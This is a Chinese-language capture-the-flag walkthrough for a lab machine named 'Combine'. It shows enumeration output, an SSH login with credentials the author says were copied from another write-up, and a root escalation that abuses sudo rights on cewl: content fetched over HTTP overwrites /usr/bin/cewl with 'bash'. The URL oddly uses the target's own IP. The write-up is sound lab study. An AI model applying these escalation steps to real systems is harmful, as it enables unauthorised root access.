find: '/proc/426/map_files': Permission denied
find: '/proc/426/fdinfo': Permission denied
find: '/proc/426/ns': Permission denied
find: '/proc/531/task/531/fd': Permission denied
find: '/proc/531/task/531/fdinfo': Permission denied
find: '/proc/531/task/531/ns': Permission denied
find: '/proc/531/fd': Permission denied
find: '/proc/531/map_files': Permission denied
find: '/proc/531/fdinfo': Permission denied
find: '/proc/531/ns': Permission denied
find: '/proc/538/task/538/fd': Permission denied
find: '/proc/538/task/538/fdinfo': Permission denied
find: '/proc/538/task/538/ns': Permission denied
find: '/proc/538/fd': Permission denied
find: '/proc/538/map_files': Permission denied
find: '/proc/538/fdinfo': Permission denied
find: '/proc/538/ns': Permission denied
find: '/proc/552/task/552/fd': Permission denied
find: '/proc/552/task/552/fdinfo': Permission denied
find: '/proc/552/task/552/ns': Permission denied
find: '/proc/552/fd': Permission denied
find: '/proc/552/map_files': Permission denied
find: '/proc/552/fdinfo': Permission denied
find: '/proc/552/ns': Permission denied
find: '/proc/553/task/553/fd': Permission denied
find: '/proc/553/task/553/fdinfo': Permission denied
find: '/proc/553/task/553/ns': Permission denied
find: '/proc/553/fd': Permission denied
find: '/proc/553/map_files': Permission denied
find: '/proc/553/fdinfo': Permission denied
find: '/proc/553/ns': Permission denied
find: '/proc/565/task/565/fd': Permission denied
find: '/proc/565/task/565/fdinfo': Permission denied
find: '/proc/565/task/565/ns': Permission denied
find: '/proc/565/fd': Permission denied
find: '/proc/565/map_files': Permission denied
find: '/proc/565/fdinfo': Permission denied
find: '/proc/565/ns': Permission denied
find: '/etc/polkit-1/localauthority': Permission denied
find: '/etc/ssl/private': Permission denied
find: '/etc/inspircd': Permission denied
/var/backups
find: '/var/log/private': Permission denied
find: '/var/log/unattended-upgrades': Permission denied
find: '/var/log/apache2': Permission denied
find: '/var/spool/rsyslog': Permission denied
find: '/var/spool/cron/crontabs': Permission denied
find: '/var/lib/polkit-1': Permission denied
find: '/var/lib/apt/lists/partial': Permission denied
find: '/var/lib/php/sessions': Permission denied
find: '/var/lib/private': Permission denied
find: '/var/cache/apt/archives/partial': Permission denied
find: '/var/cache/apparmor/ea9ed67a.0': Permission denied
find: '/var/cache/ircd-hybrid': Permission denied
find: '/var/cache/ldconfig': Permission denied
find: '/var/cache/private': Permission denied
```

可以发现/var/backups是存在的，那么去看看

```bash
www-data@Combine:/$ cd /var/backups
cd /var/backups
www-data@Combine:/var/backups$ ls
ls
alternatives.tar.0        apt.extended_states.5.gz  dpkg.status.1.gz
apt.extended_states.0     dpkg.diversions.0         group.bak
apt.extended_states.1.gz  dpkg.diversions.1.gz      gshadow.bak
apt.extended_states.2.gz  dpkg.statoverride.0       passwd.bak
apt.extended_states.3.gz  dpkg.statoverride.1.gz    shadow.bak
apt.extended_states.4.gz  dpkg.status.0
```

看一下权限

```bash
www-data@Combine:/var/backups$ ls -al
ls -al
total 804
drwxr-xr-x  2 root root     4096 Oct 14 06:25 .
drwxr-xr-x 12 root root     4096 Apr  1  2025 ..
-rw-r--r--  1 root root    51200 Oct 13 06:25 alternatives.tar.0
-rw-r--r--  1 root root    24470 Oct 10 09:16 apt.extended_states.0
-rw-r--r--  1 root root     2568 Apr 11  2025 apt.extended_states.1.gz
-rw-r--r--  1 root root     2556 Apr  4  2025 apt.extended_states.2.gz
-rw-r--r--  1 root root     2006 Apr  1  2025 apt.extended_states.3.gz
-rw-r--r--  1 root root     1542 Apr  1  2025 apt.extended_states.4.gz
-rw-r--r--  1 root root      757 Mar 30  2025 apt.extended_states.5.gz
-rw-r--r--  1 root root      356 Apr 11  2025 dpkg.diversions.0
-rw-r--r--  1 root root      168 Apr 11  2025 dpkg.diversions.1.gz
-rw-r--r--  1 root root      172 Apr  1  2025 dpkg.statoverride.0
-rw-r--r--  1 root root      161 Apr  1  2025 dpkg.statoverride.1.gz
-rw-r--r--  1 root root   541833 Oct 10 09:16 dpkg.status.0
-rw-r--r--  1 root root   138093 Oct 10 09:16 dpkg.status.1.gz
-rw-------  1 root root      703 Oct 10 09:09 group.bak
-rw-------  1 root shadow    586 Oct 10 09:09 gshadow.bak
-rw-------  1 root root     1451 Oct 10 09:11 passwd.bak
-rw-------  1 root shadow    968 Oct 10 09:11 shadow.bak
```

把所有可读的文件都读一遍，没屁用，突然想起来之前群里的讨论

```bash
某群友:我这只有apt.extended_states.0 和 apt.extended_states.[1-5].gz
```

看了下wp，卧槽，我这里也没有那个可以得到账号密码的文件，那算了，我直接抄账号密码登录

```bash
┌──(root㉿kali)-[~]
└─# ssh dashamao@192.168.56.106
The authenticity of host '192.168.56.106 (192.168.56.106)' can't be established.
ED25519 key fingerprint is SHA256:O2iH79i8PgOwV/Kp8ekTYyGMG8iHT+YlWuYC85SbWSQ.
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:1: [hashed name]
    ~/.ssh/known_hosts:3: [hashed name]
    ~/.ssh/known_hosts:7: [hashed name]
    ~/.ssh/known_hosts:8: [hashed name]
    ~/.ssh/known_hosts:9: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.56.106' (ED25519) to the list of known hosts.
dashamao@192.168.56.106's password:
Linux Combine 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
dashamao@Combine:~$ id
uid=1000(dashamao) gid=1000(dashamao) groups=1000(dashamao)
```

相当狼狈的提到user了

```bash
dashamao@Combine:~$ sudo -l
Matching Defaults entries for dashamao on Combine:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User dashamao may run the following commands on Combine:
    (ALL) NOPASSWD: /usr/bin/cewl
```

日常权限检查发现猫腻，搜了一圈cewl提权没结果，查看wp简直被吓坏了

用cewl的工具特性来进行提权，实在高

关于cewl，谷歌一下不难知道他是一种密码生成工具，可以根据爬取的网页来生成密码到指定目录

所以我们本地可以准备起一个python服务，然后内容为bash四个字，由于其他的路径没有写入权限，我们可以利用cewl把python服务的bash写入到cewl中，然后就可以进行提权

```bash
┌──(root㉿kali)-[/home/test]
└─# echo 'bash'>a

┌──(root㉿kali)-[/home/test]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

```bash
dashamao@Combine:~$ sudo /usr/bin/cewl http://192.168.56.106/a -w /usr/bin/cewl
CeWL 5.4.8 (Inclusion) Robin Wood (robin@digi.ninja) (https://digi.ninja/)
```

然后bash就被写入了cewl

最后我们只需要

```bash
sudo /usr/bin/cewl
```

即可提权到root
